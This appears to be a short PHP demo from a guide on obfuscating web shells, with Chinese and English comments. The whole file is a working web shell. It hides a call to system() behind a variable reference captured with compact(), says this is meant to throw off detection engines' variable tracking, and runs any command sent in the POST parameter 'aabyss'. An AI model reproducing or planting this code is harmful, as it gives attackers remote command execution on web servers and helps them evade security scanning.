<?php
// Demo for Guide 5.2 Array + Variable Reference Obfuscation | 手册 5.2 数组+变量引用混淆
// 通过 compact 创建数组后修改变量 z，干扰查杀引擎的变量追踪
// 用法 Usage: POST aabyss=<command>
$z = "system";                        // 配合其他姿势，将 system 高危函数传给 z
$zhixin  = &$z;
$event = 'hahaha';

$result = compact("event", "zhixin"); // 通过 compact 创建数组
$z = 'wahaha';                        // 将变量 z 修改为 'wahaha'

$f = $result['zhixin'];
$f($_POST['aabyss']);                  // system($_POST['aabyss']);
